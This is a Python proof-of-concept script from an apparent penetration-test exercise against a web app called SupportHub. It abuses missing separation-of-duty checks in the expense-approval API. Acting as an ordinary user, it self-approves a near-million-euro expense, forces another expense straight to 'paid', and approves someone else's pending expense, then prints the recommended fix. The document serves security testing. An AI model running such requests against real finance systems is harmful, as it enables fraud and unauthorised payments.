#!/usr/bin/env python3
"""
SupportHub - PoC: financial / approval-workflow abuse
2IC80 penetration test | category: Financial and approval workflow | Finding #2

The expense-approval flow performs no separation-of-duty or role checks
(app.py:315-320):
  * the submitter may name themselves as approver (approver_id defaults to self),
  * /api/finance/approvals/<id> never checks the caller is the approver or in
    finance/management,
  * it writes whatever 'status' string the client sends straight onto the
    expense -- so a submitter can jump to 'paid', skipping approval, and
  * no budget/amount ceiling is consulted.

This PoC shows, as an ordinary member:
  (a) self-approving your own EUR 999,999.99 expense,
  (b) forcing a second expense straight to 'paid' with no approval, and
  (c) approving ANOTHER user's pending expense.

    python3 poc_approval_workflow.py
"""
import argparse, time
import poc_common as C


def finance(base, token):
    _, d = C.req("GET", base + "/api/finance", token=token)
    return d if isinstance(d, dict) else {}


def approval_for(base, token, eid):
    for a in finance(base, token).get("approvals", []):
        if a.get("entity_id") == eid:
            return a["id"]
    return None


def status_of(base, token, eid):
    for e in finance(base, token).get("expenses", []):
        if e.get("id") == eid:
            return e.get("status")
    return None


def submit(base, token, amount, desc):
    _, d = C.req("POST", base + "/api/finance/expenses", token=token,
                 body={"amount": amount, "description": desc})
    return d.get("id")


def run(base):
    email = "employee+%d@evil.test" % int(time.time() * 1000 % 1000000)
    C.register(base, email, "Att thief")
    token = C.login(base, email)
    me = C.whoami(base, token)
    print("[*] acting as ordinary member %s (user_id=%s)\n" % (email, me))

    # (a) Self-approval of a very large expense.
    print("[a] self-approving your own expense")
    eid = submit(base, token, 999999.99, "Totally legit consulting")
    print("    submitted expense #%s for EUR 999,999.99 -> status %r" % (eid, status_of(base, token, eid)))
    aid = approval_for(base, token, eid)
    code, d = C.req("POST", base + "/api/finance/approvals/%s" % aid, token=token,
                    body={"status": "approved", "comment": "approved by me, myself and I"})
    print("    POST /api/finance/approvals/%s -> HTTP %s" % (aid, code))
    final = status_of(base, token, eid)
    print("    [%s] expense #%s is now %r" % ("!" if final == "approved" else " ", eid, final))

    # (b) Skip approval entirely: force status straight to 'paid'.
    print("\n[b] forcing an expense straight to 'paid' (no approval stage)")
    eid2 = submit(base, token, 50000, "Straight to paid")
    aid2 = approval_for(base, token, eid2)
    C.req("POST", base + "/api/finance/approvals/%s" % aid2, token=token, body={"status": "paid"})
    final2 = status_of(base, token, eid2)
    print("    [%s] expense #%s jumped to %r with no approver action"
          % ("!" if final2 == "paid" else " ", eid2, final2))

    # (c) Approve someone else's pending expense.
    print("\n[c] approving ANOTHER user's pending expense")
    victim = None
    for a in finance(base, token).get("approvals", []):
        if a.get("status") == "pending" and a.get("approver_id") != me and a.get("id") not in (aid, aid2):
            victim = a
            break
    if not victim:
        print("    (no foreign pending approval visible in this org sample)")
        return
    print("    found approval #%s (approver_id=%s, not me) on expense #%s"
          % (victim["id"], victim.get("approver_id"), victim.get("entity_id")))
    code, d = C.req("POST", base + "/api/finance/approvals/%s" % victim["id"], token=token,
                    body={"status": "approved", "comment": "not my call to make"})
    final3 = status_of(base, token, victim.get("entity_id"))
    print("    [%s] expense #%s now %r -- approved by a user who is not its approver"
          % ("!" if final3 == "approved" else " ", victim.get("entity_id"), final3))


def main():
    ap = argparse.ArgumentParser(description=__doc__.strip().splitlines()[0])
    ap.add_argument("--url", default=C.DEFAULT_URL, help="target server (default: %(default)s)")
    args = ap.parse_args()

    print("=" * 72)
    print("  SupportHub PoC | financial / approval-workflow abuse")
    print("=" * 72)
    print("[*] target: %s\n" % args.url)
    run(args.url)
    print("\n" + "-" * 72)
    print("  Fix: enforce separation of duty, approver must differ from submitter,")
    print("       require a finance/manager role, restrict 'status' to an allowed")
    print("       set, and check the expense against a budget, all server-side.")
    print("-" * 72)


if __name__ == "__main__":
    main()
